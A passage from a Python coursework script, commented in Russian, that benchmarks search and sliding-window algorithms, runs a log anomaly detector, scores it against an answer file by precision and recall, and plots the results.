    t_freq_ht: list[float] = bench_data["t_freq_ht"]  # type: ignore[assignment]
    t_window_2p: list[float] = bench_data["t_window_2ptr"]  # type: ignore[assignment]
    t_window_nv: list[float] = bench_data["t_window_naive"]  # type: ignore[assignment]
    t_sig_bm: list[float] = bench_data["t_sig_bm"]  # type: ignore[assignment]
    t_sig_kmp: list[float] = bench_data["t_sig_kmp"]  # type: ignore[assignment]
    cmp_bm: list[int] = bench_data["cmp_bm"]  # type: ignore[assignment]
    cmp_kmp: list[int] = bench_data["cmp_kmp"]  # type: ignore[assignment]
    cmp_naive: list[int] = bench_data["cmp_naive"]  # type: ignore[assignment]
    slopes: dict[str, float] = bench_data["slopes"]  # type: ignore[assignment]

    # Панель 1: Масштабирование всех 3 этапов детектора (log-log)
    ax1 = axes[0, 0]
    ax1.loglog(sizes, t_sig_bm, "o-", color="#1f77b4", lw=2.2,
               label=f"Сигнатуры (Бойер–Мур, k={slopes['sig_bm']:.2f})")
    ax1.loglog(sizes, t_freq_ht, "s-", color="#2ca02c", lw=2.2,
               label=f"Частоты (своя HashTable, k={slopes['freq_ht']:.2f})")
    ax1.loglog(sizes, t_window_2p, "^-", color="#9467bd", lw=2.2,
               label=f"Окно 10 с (2 указателя, k={slopes['win_2ptr']:.2f})")
    ref_lin = [t_freq_ht[0] * (n / sizes[0]) for n in sizes]
    ax1.loglog(sizes, ref_lin, "--", color="gray", lw=1.4, label="Эталон O(n) (k=1.00)")
    ax1.set_title("1. Время этапов детектора от размера журнала\n(log-log, медиана 5 запусков)", fontweight="bold")
    ax1.set_xlabel("Число записей журнала n")
    ax1.set_ylabel("Время выполнения, с")
    ax1.grid(True, which="both", alpha=0.35)
    ax1.legend(fontsize=8.3, loc="upper left")

    # Панель 2: Скользящее окно — два указателя O(n) против наивного O(k^2)
    ax2 = axes[0, 1]
    ax2.loglog(nw_sizes, t_window_nv, "s-", color="#d62728", lw=2.2,
               label=f"Наивный пересчёт O(k²) (k={slopes['win_naive']:.2f})")
    ax2.loglog(sizes, t_window_2p, "^-", color="#9467bd", lw=2.2,
               label=f"Два указателя O(n) (k={slopes['win_2ptr']:.2f})")
    ref_quad = [t_window_nv[0] * ((n / nw_sizes[0]) ** 2) for n in nw_sizes]
    ax2.loglog(nw_sizes, ref_quad, ":", color="#ff7f0e", lw=1.5, label="Эталон наклона O(n²) (k=2.00)")
    ax2.set_title("2. Всплесковое окно: 2 указателя против наивного эталона\n(при n=30 000: ускорение в "
                  f"{t_window_nv[-1] / t_window_2p[sizes.index(30_000)]:.0f}x)", fontweight="bold")
    ax2.set_xlabel("Число записей журнала n")
    ax2.set_ylabel("Время выполнения, с")
    ax2.grid(True, which="both", alpha=0.35)
    ax2.legend(fontsize=8.3, loc="upper left")

    # Панель 3: Сравнения символов и время поиска 6 сигнатур (Бойер–Мур vs КМП vs Наивный)
    ax3 = axes[1, 0]
    ax3.loglog(sizes, cmp_naive, "d--", color="#d62728", lw=1.8, label="Наивный поиск (сравнений)")
    ax3.loglog(sizes, cmp_kmp, "s-", color="#ff7f0e", lw=2.2, label="КМП (сравнений)")
    ax3.loglog(sizes, cmp_bm, "o-", color="#1f77b4", lw=2.2, label="Бойер–Мур (сравнений)")
    _ = t_sig_kmp  # отражается в таблице отчёта; здесь фокус на сравнениях символов
    ax3.set_title(
        f"3. Поиск 6 сигнатур в details: число сравнений символов\n"
        f"(при n={sizes[-1]:,}: БМ меньше КМП в {cmp_kmp[-1] / cmp_bm[-1]:.1f}x раз)",
        fontweight="bold",
    )
    ax3.set_xlabel("Число записей журнала n")
    ax3.set_ylabel("Суммарное число сравнений символов")
    ax3.grid(True, which="both", alpha=0.35)
    ax3.legend(fontsize=8.3, loc="upper left")

    # Панель 4: Точность и полнота от порога всплеска (threshold)
    ax4 = axes[1, 1]
    thrs = [row[0] for row in threshold_sweep]
    precs = [row[1] * 100.0 for row in threshold_sweep]
    recs = [row[2] * 100.0 for row in threshold_sweep]
    f1s = [row[3] * 100.0 for row in threshold_sweep]
    ax4.plot(thrs, precs, "o-", color="#1f77b4", lw=2.2, label="Precision (%)")
    ax4.plot(thrs, recs, "s-", color="#2ca02c", lw=2.2, label="Recall (%)")
    ax4.plot(thrs, f1s, "^--", color="#9467bd", lw=1.8, label="F1-мера (%)")
    ax4.axvline(DEFAULT_THRESHOLD, color="gray", linestyle=":", lw=1.5,
                label=f"Выбранный порог = {DEFAULT_THRESHOLD}")
    ax4.set_ylim(-5, 108)
    ax4.set_title("4. Верификация по файлу-ответу: зависимость Precision/Recall\nот порога всплеска (3 типа событий + 6 сигнатур)",
                  fontweight="bold")
    ax4.set_xlabel("Порог событий в 10-секундном окне (threshold)")
    ax4.set_ylabel("Метрика качества, %")
    ax4.legend(fontsize=8.3, loc="lower right")

    fig.suptitle(
        f"ДЗ 3 (КИМ-03). Обнаружение аномалий в журналах ОС (ГК «Астра») — Вариант {variant} (seed={seed})",
        fontsize=13.5,
        fontweight="bold",
        y=0.99,
    )
    plt.tight_layout()

    out_path = Path(__file__).resolve().with_name(f"dz03_graphs_variant{variant}.png")
    fig.savefig(out_path, dpi=150, bbox_inches="tight")
    plt.close(fig)
    print(f"\nГрафики сохранены: {out_path}")
    return out_path


# ---------------------------------------------------------------------------
# 8. Запуск детектора и итоговая верификация (шаг 6)
# ---------------------------------------------------------------------------


def run_detector_and_verify(
    records: list[Record],
    answers_path: Path | None,
    variant: int,
    seed: int,
    bench_data: dict[str, object],
) -> None:
    """Полный прогон детектора (частоты, всплески, сигнатуры) и сверка с ответом."""
    print(f"\n=== ПОЛНЫЙ ПРОГОН ДЕТЕКТОРА (Вариант {variant}, seed={seed}, записей={len(records)}) ===")

    # 1. Частотный анализ на собственной HashTable и сверка с Counter
    ht_freq = event_frequencies(records)
    ht_freq.check_invariants()
    ref_counter = Counter((p, e) for (_t, p, e, _d) in records)
    assert sorted(ht_freq.items()) == sorted(ref_counter.items())
    print(
        f"\n[Этап 1] Частотный анализ (собственная HashTable): "
        f"уникальных пар (process, event_type) = {ht_freq.size}, "
        f"ёмкость = {ht_freq.capacity}, load_factor = {ht_freq.load_factor:.3f}, "
        f"max цепочка = {max(ht_freq.chain_lengths())}, сверка с Counter: OK"
    )

    by_event: dict[str, int] = {}
    for (_proc, etype), cnt in ht_freq.items():  # type: ignore[misc]
        by_event[str(etype)] = by_event.get(str(etype), 0) + int(cnt)  # type: ignore[arg-type]
    print("  Суммарно по типам событий:", dict(sorted(by_event.items(), key=lambda kv: -kv[1])))

    top_pairs = sorted(ht_freq.items(), key=lambda kv: -int(kv[1]))[:8]  # type: ignore[arg-type]
    print("  Топ-8 пар (process, event_type):")
    for (proc, etype), cnt in top_pairs:  # type: ignore[misc]
        print(f"    ({proc}, {etype}): {cnt}")

    # 2. Всплесковые аномалии (мониторируемые типы событий, окно 10 с, порог DEFAULT_THRESHOLD)
    print(f"\n[Этап 2] Поиск всплесков (окно={WINDOW:.0f} с, порог>{DEFAULT_THRESHOLD}, типы={MONITORED_BURST_TYPES}):")
    burst_rows_all: set[int] = set()
    burst_rows_by_type: dict[str, set[int]] = {}
    for etype in MONITORED_BURST_TYPES:
        wins, rows_found = burst_anomaly_details(records, etype, WINDOW, DEFAULT_THRESHOLD)
        # Сверка количества окон с контрактным burst_windows
        assert len(wins) == len(burst_windows(records, etype, WINDOW, DEFAULT_THRESHOLD))
        burst_rows_by_type[etype] = rows_found
        burst_rows_all |= rows_found
        episodes = group_burst_episodes(wins)
        print(f"  Тип {etype}: найдено окон={len(wins)}, эпизодов={len(episodes)}, строк={len(rows_found)}")
        for ep in episodes:
            print(
                f"    эпизод строки [{ep['start_index']}..{ep['end_index']}], "
                f"t=[{ep['t_start']:.0f}..{ep['t_end']:.0f}] с, max в окне={ep['max_count']}"
            )

    # 3. Поиск сигнатур алгоритмом Бойера–Мура
    print(f"\n[Этап 3] Поиск сигнатур алгоритмом Бойера–Мура ({len(DEFAULT_SIGNATURES)} шаблонов):")
    sig_hits = find_signatures(records, DEFAULT_SIGNATURES)
    sig_rows: set[int] = {row_idx for row_idx, _sig, _pos in sig_hits}
    for row_idx, sig, pos in sig_hits:
        ts, proc, etype, _details = records[row_idx]
        print(f"  строка {row_idx:>6} (t={ts:>8.0f} с, {proc}/{etype}): pos={pos}, сигнатура={sig!r}")

    found_all = burst_rows_all | sig_rows
    print(f"\nИтого обнаружено уникальных аномальных строк: {len(found_all)} "
          f"(всплески={len(burst_rows_all)}, сигнатуры={len(sig_rows)})")

    if answers_path is None or not answers_path.is_file():
        print("\nФайл-ответ не указан/не найден — этап 6 (Precision/Recall) пропущен.")
        return

    # 4. Верификация по файлу-ответу (шаг 6 КИМ-03)
    answer_all = load_answer_positions(str(answers_path))
    raw_answers = json.loads(answers_path.read_text(encoding="utf-8"))
    ans_burst_rows: set[int] = set()
    for b in raw_answers.get("bursts", []):
        ans_burst_rows.update(range(int(b["start_index"]), int(b["end_index"]) + 1))
    ans_sig_rows: set[int] = set()
    for s in raw_answers.get("signatures", []):
        ans_sig_rows.update(int(idx) for idx in s.get("indices", []))

    precision, recall = detector_metrics(found_all, answer_all)
    f1 = (2 * precision * recall / (precision + recall)) if (precision + recall) else 0.0
    tp = found_all & answer_all
    fp = sorted(found_all - answer_all)
    fn = sorted(answer_all - found_all)

    print("\n=== ИТОГОВАЯ ВЕРИФИКАЦИЯ ПО ФАЙЛУ-ОТВЕТУ (ШАГ 6) ===")
    print(f"Эталонных строк: {len(answer_all)} (всплески={len(ans_burst_rows)}, сигнатуры={len(ans_sig_rows)})")
    print(f"TP={len(tp)}, FP={len(fp)}, FN={len(fn)}")
    print(f"Precision = {precision:.4f} ({precision * 100:.2f}%)")
    print(f"Recall    = {recall:.4f} ({recall * 100:.2f}%)")
    print(f"F1-score  = {f1:.4f} ({f1 * 100:.2f}%)")

    p_sig, r_sig = detector_metrics(sig_rows, ans_sig_rows)
    p_bst, r_bst = detector_metrics(burst_rows_all, ans_burst_rows)
    print(f"  По сигнатурам: Precision={p_sig:.4f}, Recall={r_sig:.4f}")
    print(f"  По всплескам:  Precision={p_bst:.4f}, Recall={r_bst:.4f}")

    if fp:
        print("  Ложноположительные строки (FP):")
        for idx in fp:
            print(f"    строка {idx}: {records[idx]}")
    if fn:
        print("  Пропущенные строки (FN) — количество:", len(fn))

    # Сравнение с однотипным режимом (только login) — демонстрация причины возможных пропусков
    login_only = burst_rows_by_type["login"] | sig_rows
    p_log, r_log = detector_metrics(login_only, answer_all)
    print(
        f"  Справочно (если контролировать только event_type='login'): "
        f"TP={len(login_only & answer_all)}, FP={len(login_only - answer_all)}, "
        f"FN={len(answer_all - login_only)}, Precision={p_log:.4f}, Recall={r_log:.4f}"
    )

    # Исследование чувствительности к порогу всплеска
    thresholds = [3, 5, 7, 10, 15, 20, 30, 50, 70]
    sweep: list[tuple[int, float, float, float, int, int, int]] = []
    print("\nЧувствительность к порогу всплеска (3 типа событий + сигнатуры):")
    print(f"{'Порог':>6} {'TP':>5} {'FP':>5} {'FN':>5} {'Precision':>10} {'Recall':>10} {'F1':>10}")
    for thr in thresholds:
        b_set: set[int] = set()
        for et in MONITORED_BURST_TYPES:
            _, r_set = burst_anomaly_details(records, et, WINDOW, thr)
            b_set |= r_set
        cand = b_set | sig_rows
        pr, rc = detector_metrics(cand, answer_all)
        f1_t = (2 * pr * rc / (pr + rc)) if (pr + rc) else 0.0
        tp_t = len(cand & answer_all)
        fp_t = len(cand - answer_all)
        fn_t = len(answer_all - cand)
        sweep.append((thr, pr, rc, f1_t, tp_t, fp_t, fn_t))
        print(f"{thr:>6} {tp_t:>5} {fp_t:>5} {fn_t:>5} {pr:>10.4f} {rc:>10.4f} {f1_t:>10.4f}")

    plot_results(bench_data, sweep, variant, seed)


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--variant", type=int, default=8, help="номер варианта (по умолчанию 8)")
    ap.add_argument("--log", help="путь к CSV-журналу (generate_data.py --only logs)")
    ap.add_argument("--answers", help="путь к файлу-ответу с позициями аномалий")
    args = ap.parse_args()

    seed = 30 + args.variant
    random.seed(seed)
    np.random.seed(seed)

    self_check()

    log_path, answers_path = resolve_data_paths(args.variant, args.log, args.answers)
    print(f"\nЧтение журнала: {log_path}")
    records = parse_log(str(log_path))
    bench_data = run_benchmarks(records)
    run_detector_and_verify(records, answers_path, args.variant, seed, bench_data)


if __name__ == "__main__":
    main()
